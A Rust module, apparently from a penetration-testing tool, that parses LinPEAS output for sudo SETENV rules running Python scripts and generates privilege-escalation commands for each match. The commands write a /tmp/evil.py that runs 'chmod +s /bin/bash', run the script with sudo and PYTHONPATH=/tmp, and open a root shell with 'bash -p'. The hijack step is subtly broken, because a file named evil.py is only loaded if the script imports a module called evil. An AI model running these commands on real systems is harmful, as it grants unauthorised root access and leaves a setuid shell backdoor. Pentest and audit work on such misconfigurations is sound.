//! Detect PYTHONPATH hijack opportunities from sudo SETENV rules in LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;
use crate::util::basename;

fn sudo_rule_header_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"\([^)]+\)\s+(.+)").unwrap())
}

fn python_bin_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)^python[23]?(?:\.\d+)?$").unwrap())
}

fn flag_prefix_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(?:[A-Za-z_]+\s*:\s*)*").unwrap())
}

/// Return (python_path, script_path, nopasswd) for SETENV+python sudo rules.
pub fn parse_pythonpath_section(section_text: &str) -> Vec<(String, String, bool)> {
    let mut results: Vec<(String, String, bool)> = Vec::new();
    let mut seen: Vec<(String, String)> = Vec::new();

    for line in section_text.lines() {
        let Some(m) = sudo_rule_header_re().captures(line) else {
            continue;
        };
        let rest = &m[1];
        if !rest.to_uppercase().contains("SETENV") {
            continue;
        }
        let nopasswd = rest.to_uppercase().contains("NOPASSWD");
        let cmd = flag_prefix_re().replace(rest, "").into_owned();
        let cmd = cmd.trim();
        let parts: Vec<&str> = cmd.split_whitespace().collect();
        if parts.len() < 2 {
            continue;
        }
        let python_path = parts[0];
        if !python_bin_re().is_match(basename(python_path)) {
            continue;
        }
        let script_path = parts[1];
        if !script_path.starts_with('/') {
            continue;
        }
        let key = (python_path.to_string(), script_path.to_string());
        if seen.contains(&key) {
            continue;
        }
        seen.push(key);
        results.push((
            python_path.to_string(),
            script_path.to_string(),
            nopasswd,
        ));
    }

    results
}

pub fn generate_commands(python_path: &str, script_path: &str) -> Vec<String> {
    vec![
        format!("grep \"^import\\|^from\" {script_path} 2>/dev/null"),
        "echo 'import os; os.system(\"chmod +s /bin/bash\")' > /tmp/evil.py".to_string(),
        format!("sudo PYTHONPATH=/tmp {python_path} {script_path}"),
        "/bin/bash -p".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    let mut findings: Vec<Finding> = Vec::new();
    for (python_path, script_path, nopasswd) in parse_pythonpath_section(section_text) {
        let severity = if nopasswd { "CRITICAL" } else { "HIGH" };
        findings.push(Finding {
            binary: Some(basename(&python_path).to_string()),
            full_path: Some(python_path.clone()),
            script: Some(script_path.clone()),
            severity: severity.to_string(),
            ftype: "pythonpath".to_string(),
            nopasswd: Some(nopasswd),
            commands: generate_commands(&python_path, &script_path),
            ..Default::default()
        });
    }
    findings
}
